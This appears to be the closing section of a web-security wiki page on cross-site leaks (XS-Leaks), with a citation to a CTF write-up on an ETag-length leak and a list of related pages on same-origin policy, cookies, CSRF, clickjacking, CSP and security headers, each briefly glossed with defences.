- Takeshi Kaneko — *Cross-Site ETag Length Leak* (ETag-length / HTTP 431 / `history.length` chain, SECCON CTF 14 Quals, 2025-12-26): <https://blog.arkark.dev/2025/12/26/etag-length-leak>

---

## Related

- [[Same-Origin-Policy]] — the boundary XS-Leaks measure around without ever crossing.
- [[Clickjacking]] — the other cross-origin framing attack; `frame-ancestors` closes both delivery paths at once.
- [[postMessage-Vulnerabilities]] — wildcard `targetOrigin` broadcasts, the one member of this family that leaks data directly rather than by inference.
- [[Cross-Origin-Resource-Sharing-(CORS)]] — the opt-in read channel; contrast with XS-Leaks, which need no opt-in at all.
- [[Cross-site-Request-Forgery-(CSRF-XSRF)]] — cross-site writes rather than cross-site reads; both are neutralised by `SameSite` on the session cookie.
- [[SameSite-Cookie-Bypass]] — when the cookie defence that underpins most XS-Leak mitigation does not apply.
- [[Cookie-Attributes]] — `SameSite`, `Secure`, `HttpOnly` and the partitioning attributes that decide whether a cross-site load is authenticated.
- [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Content-Security-Policy|Content Security Policy]] — where `frame-ancestors` lives, alongside the rest of the policy model.
- [[Crypto-and-Configuration/HTTP-Security-Response-Headers/HTTP-Security-Response-Headers|HTTP Security Response Headers]] — COOP, COEP, CORP and Fetch Metadata in the wider response-header hardening set.
- [[Web-Cache-Deception]] — a different cache-abuse class that shares the "separate domain for user content" and `Cache-Control` remediations.
